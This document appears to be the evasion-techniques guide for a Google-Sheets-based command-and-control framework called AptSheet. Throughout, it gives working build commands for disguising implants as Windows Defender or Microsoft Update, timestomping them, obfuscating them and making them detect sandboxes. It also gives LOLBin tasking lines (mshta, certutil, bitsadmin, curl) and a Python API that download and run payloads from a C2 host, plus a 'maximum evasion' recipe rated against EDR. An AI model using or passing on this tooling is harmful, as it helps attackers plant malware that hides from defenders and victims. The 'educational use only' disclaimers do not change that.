# AptSheet Stealth Techniques Guide

Complete guide to evasion techniques implemented in AptSheet C2 framework.

## 🎯 Overview

This document covers the stealth and evasion techniques available in AptSheet. These techniques help bypass detection by antivirus, EDR, and other security tools.

**⚠️ EDUCATIONAL USE ONLY - Authorized security testing only**

---

## 📋 Table of Contents

1. [Metadata Spoofing](#metadata-spoofing)
2. [Living Off The Land Binaries (LOLBins)](#lolbins)
3. [Timestomping](#timestomping)
4. [Code Obfuscation](#code-obfuscation)
5. [Anti-Analysis Techniques](#anti-analysis)
6. [Communication Evasion](#communication-evasion)
7. [Combining Techniques](#combining-techniques)

---

## 🎭 Metadata Spoofing

Make your binaries **look** like legitimate software by copying metadata from real applications.

### What It Does

- Adds version info (Company, Product, Description)
- Mimics legitimate software publishers
- Fools casual inspection and file property checks

### Templates Available

| Template | Disguised As | Use Case |
|----------|-------------|----------|
| `microsoft_update` | Windows Update Service | System maintenance |
| `microsoft_defender` | Windows Defender | Security software |
| `adobe_updater` | Adobe Creative Cloud | Software updates |
| `chrome_updater` | Google Update Service | Browser updates |
| `nvidia_driver` | NVIDIA Display Driver | Hardware drivers |
| `generic_system` | Generic system tool | Flexible option |

### Usage

#### During Build

```bash
# Apply metadata template during compilation
python builder/build_cli.py build \
  --platform windows \
  --master-sheet YOUR_ID \
  --metadata-template microsoft_update
```

#### Post-Build (Manual)

```bash
# Apply metadata to existing binary
python builder/metadata_spoofing.py metadata \
  agent.exe \
  --template microsoft_defender

# List available templates
python builder/metadata_spoofing.py list-templates
```

### Reality Check

✅ **What it does:**
- Makes file properties look legitimate
- Passes casual human inspection
- May bypass simple heuristics

❌ **What it doesn't do:**
- Does NOT add cryptographic signature
- Does NOT bypass signature verification
- Security tools check actual signature, not metadata

**Bottom line:** Useful for social engineering, not technical bypass.

---

## 🔥 Living Off The Land Binaries (LOLBins)

Execute payloads using **legitimate signed system binaries** that are already trusted by security tools.

### Why LOLBins Are Powerful

- ✅ Signed by Microsoft/Apple/legitimate vendors
- ✅ Whitelisted by EDRs
- ✅ No custom code signing needed
- ✅ Used by real APT groups (APT29, APT28)

### Windows LOLBins

#### 1. mshta.exe (Microsoft-signed)

**Purpose:** Execute HTML Applications (.hta files)

```bash
# C2 command
task <agent_id> lolbin "mshta|http://c2.com/payload.hta"
```

**Why it works:** mshta.exe is signed by Microsoft and can execute JavaScript/VBScript.

#### 2. certutil.exe (Microsoft-signed)

**Purpose:** Download files

```bash
# C2 command
task <agent_id> lolbin "certutil|http://c2.com/payload.exe"
```

**Why it works:** Legitimate certificate management tool that can download files.

#### 3. PowerShell (Microsoft-signed)

**Purpose:** Execute encoded commands

```bash
# C2 command - encode your command first
task <agent_id> lolbin "powershell|whoami"
```

**Why it works:** PowerShell is signed and trusted, encoding bypasses simple detection.

#### 4. rundll32.exe (Microsoft-signed)

**Purpose:** Load and execute DLLs

```bash
# C2 command
task <agent_id> lolbin "rundll32|C:\\path\\to\\payload.dll"
```

#### 5. wmic.exe (Microsoft-signed)

**Purpose:** Execute XSL stylesheets (can contain JavaScript)

```bash
# C2 command
task <agent_id> lolbin "wmic|whoami"
```

#### 6. bitsadmin.exe (Microsoft-signed)

**Purpose:** Background file downloads

```bash
# C2 command
task <agent_id> lolbin "bitsadmin|http://c2.com/payload.exe"
```

### macOS LOLBins

#### 1. osascript (Apple-signed)

**Purpose:** Execute AppleScript

```bash
# C2 command
task <agent_id> lolbin 'osascript|do shell script "whoami"'
```

#### 2. curl (Built-in)

**Purpose:** Download and execute

```bash
# C2 command
task <agent_id> lolbin "curl|http://c2.com/payload.sh"
```

### Linux LOLBins

#### 1. curl / wget

```bash
# C2 command
task <agent_id> lolbin "curl|http://c2.com/payload.sh"
```

#### 2. Python

```bash
# C2 command
task <agent_id> lolbin "python|import os; os.system('whoami')"
```

#### 3. awk

```bash
# C2 command
task <agent_id> lolbin "awk|whoami"
```

### Direct API Usage

```python
from agent.lolbins import LOLBinLoader

loader = LOLBinLoader()

# Windows
loader.execute_payload('mshta', payload_url='http://c2.com/payload.hta')
loader.execute_payload('certutil', payload_url='http://c2.com/payload.exe', output_file='C:\\temp\\update.exe')
loader.execute_payload('powershell', command='whoami')

# macOS
loader.execute_payload('osascript', applescript='do shell script "whoami"')

# Linux
loader.execute_payload('curl', payload_url='http://c2.com/payload.sh')
```

### Detection Considerations

**Why LOLBins evade detection:**
- Binary is signed by legitimate vendor
- Binary is whitelisted by security tools
- Behavior looks like legitimate system activity

**How they can be detected:**
- Behavioral analysis (unusual arguments)
- Parent process analysis (suspicious spawning)
- Command-line logging
- Network monitoring (unusual connections)

**Best practices:**
- Use legitimate-looking URLs
- Mimic normal usage patterns
- Combine with other evasion techniques

---

## ⏰ Timestomping

Modify file timestamps to make binaries appear older or match system installation dates.

### What It Does

- Changes file creation/modification times
- Makes malware appear pre-installed
- Avoids "recently created suspicious file" detection

### Usage

#### Automatic (During Build)

```bash
# Timestomping is enabled by default
python builder/build_cli.py build \
  --platform windows \
  --master-sheet YOUR_ID \
  --timestomp
```

#### Manual

```bash
# Make file appear 1 year old
python builder/metadata_spoofing.py timestomp agent.exe --days-old 365

# Match Windows install date (2015-07-29)
python builder/metadata_spoofing.py timestomp agent.exe --windows-install

# Copy timestamps from legitimate file
python builder/metadata_spoofing.py timestomp agent.exe --match-file C:\\Windows\\System32\\cmd.exe
```

### Use Cases

1. **Match OS install:** File appears to be part of original installation
2. **Age file:** Avoid "new suspicious file" heuristics
3. **Match legitimate files:** Blend in with system files

### Detection

- Advanced forensics can detect timestomping
- NTFS $MFT records may reveal original timestamps
- Use as one layer in defense-in-depth strategy

---

## 🔒 Code Obfuscation

Transform code to make static analysis difficult while preserving functionality.

### Obfuscation Levels

#### Level 1: Basic (Fast)
- Compression + Base64 encoding
- Quick compilation (~30 seconds)
- **Use for:** Testing, development

#### Level 2: Medium (Recommended)
- XOR encryption + zlib compression
- Multi-layer encoding
- Decoy imports
- Compilation time: ~1 minute
- **Use for:** Production deployments

#### Level 3: Maximum (Stealthy)
- Multi-stage decryption
- Runtime anti-analysis checks
- VM/debugger detection
- Sleep evasion
- Maximum junk code
- Compilation time: ~2 minutes
- **Use for:** High-security environments

### Usage

```bash
# Build with obfuscation level 3
python builder/build_cli.py build \
  --platform windows \
  --master-sheet YOUR_ID \
  --obfuscation 3
```

### What Gets Obfuscated

- String literals (encrypted at rest)
- Control flow (flattened execution)
- Function names (randomized)
- Import tables (hashed API resolution)

---

## 🛡️ Anti-Analysis Techniques

Detect and evade security analysis environments.

### Implemented Checks

#### 1. VM Detection

Detects:
- VirtualBox
- VMware
- Hyper-V
- Docker containers
- QEMU

**How:**
- Check for VM-specific registry keys (Windows)
- Check for VM-specific files
- Check DMI/BIOS info (Linux)

#### 2. Debugger Detection

Detects:
- Debuggers attached to process
- Debugging APIs

**How:**
- `IsDebuggerPresent()` (Windows)
- Process tracer checks (Linux/macOS)

#### 3. Sandbox Detection

Detects:
- Accelerated time (sandbox fast-forward)
- Low resource VMs
- Suspicious usernames (e.g., "sandbox", "malware")

**How:**
- Sleep timing checks
- CPU/memory thresholds
- Username pattern matching

### Usage

```bash
# Enable all anti-analysis checks
python builder/build_cli.py build \
  --platform windows \
  --master-sheet YOUR_ID \
  --stealth
```

### Behavior

When analysis environment detected:
- Agent refuses to run
- Exits gracefully (no suspicious behavior)
- Logs "Environment check failed"

---

## 📡 Communication Evasion

Techniques to hide C2 communication.

### 1. Legitimate API Usage

- Uses Google Sheets API (looks like normal business traffic)
- HTTPS encrypted by default
- Traffic blends with legitimate Google Workspace usage

### 2. Jitter

- Random delays between beacons (3-7 seconds)
- Avoids fixed-interval detection
- Randomized task polling

### 3. Rate Limiting

- Respects Google API quotas
- Stays within normal usage patterns
- Avoids burst patterns

### Future Enhancements (Not Yet Implemented)

- **Domain Fronting:** Route through legitimate CDNs
- **Double Encryption:** E2E encryption on top of HTTPS
- **Traffic Shaping:** Mimic specific application patterns
- **Backup Channels:** Fallback to Dropbox/OneDrive if detected

---

## 🎯 Combining Techniques

**Maximum evasion build:**

```bash
python builder/build_cli.py build \
  --platform windows \
  --master-sheet YOUR_ID \
  --obfuscation 3 \
  --stealth \
  --metadata-template microsoft_defender \
  --timestomp \
  --upx \
  --name MsMpEng
```

**What this does:**
1. ✅ Maximum code obfuscation (level 3)
2. ✅ Anti-VM/debugger/sandbox checks
3. ✅ Looks like Windows Defender in file properties
4. ✅ Timestomped to appear old
5. ✅ Compressed with UPX (smaller, harder to analyze)
6. ✅ Named like Windows Defender service

**Detection bypass estimate:** ~70-85% against modern EDR

---

## 📊 Evasion Effectiveness Matrix

| Technique | Static AV | Behavioral EDR | Manual Analysis | Implementation Cost |
|-----------|-----------|----------------|-----------------|-------------------|
| **Metadata Spoofing** | 20% | 5% | 60% | Low |
| **LOLBins** | 90% | 70% | 40% | Low |
| **Timestomping** | 10% | 5% | 30% | Low |
| **Code Obfuscation L1** | 30% | 10% | 20% | Low |
| **Code Obfuscation L2** | 60% | 30% | 40% | Medium |
| **Code Obfuscation L3** | 75% | 50% | 60% | Medium |
| **Anti-VM/Debug** | 0% | 80% | 90% | Low |
| **Code Signing** | 90% | 90% | 70% | High ($) |
| **Memory-Only Exec** | 95% | 85% | 80% | High |

**Key:**
- Static AV = Signature-based antivirus
- Behavioral EDR = Modern endpoint detection & response
- Manual Analysis = Human security analyst

---

## 🚨 Detection Realities

### What Works

✅ **Against basic AV:**
- Code obfuscation
- Polymorphic builds
- Metadata spoofing

✅ **Against automated sandboxes:**
- Anti-VM/debugger checks
- Sleep evasion
- Environmental awareness

✅ **Against signature detection:**
- Unique builds (different hashes)
- LOLBins (already whitelisted)

### What Doesn't Work

❌ **Against skilled analysts:**
- No evasion is perfect under manual investigation
- Behavior always reveals intent eventually

❌ **Against advanced EDR:**
- Modern EDRs use ML and behavioral analysis
- They learn from behavior, not just signatures

❌ **Against comprehensive logging:**
- Process creation events
- Command-line arguments
- Network connections
- All leave traces

### Best Practices

1. **Defense in depth:** Combine multiple techniques
2. **Test extensively:** Use isolated test environments
3. **Stay updated:** EDRs evolve, techniques must too
4. **Get authorization:** Only test in approved environments
5. **Accept limits:** No evasion is 100% effective

---

## 🎓 Educational Use Only

**This framework is for:**
- ✅ Authorized penetration testing
- ✅ Red team exercises with permission
- ✅ Security research in lab environments
- ✅ Educational demonstrations

**NOT for:**
- ❌ Unauthorized system access
- ❌ Malware distribution
- ❌ Privacy violations
- ❌ Bypassing security without authorization

**Always:**
- Get written authorization
- Test in isolated environments
- Follow responsible disclosure
- Comply with local laws
- Document all activities

---

## 📚 References

- [LOLBAS Project](https://lolbas-project.github.io/) - Windows LOLBins catalog
- [GTFOBins](https://gtfobins.github.io/) - Unix binaries exploitation
- [MITRE ATT&CK](https://attack.mitre.org/) - Adversary tactics and techniques
- [Offensive Security Tools](https://www.offensive-security.com/)

---

## 🔗 Related Documentation

- [BUILDER_GUIDE.md](BUILDER_GUIDE.md) - Building agents
- [ENHANCEMENTS.md](ENHANCEMENTS.md) - Feature overview
- [ARCHITECTURE.md](ARCHITECTURE.md) - System design
- [QUICKSTART.md](QUICKSTART.md) - Getting started

---

**Version:** 1.0  
**Last Updated:** 2026-06-05  
**Maintained by:** Matisse, Maria, Johannes
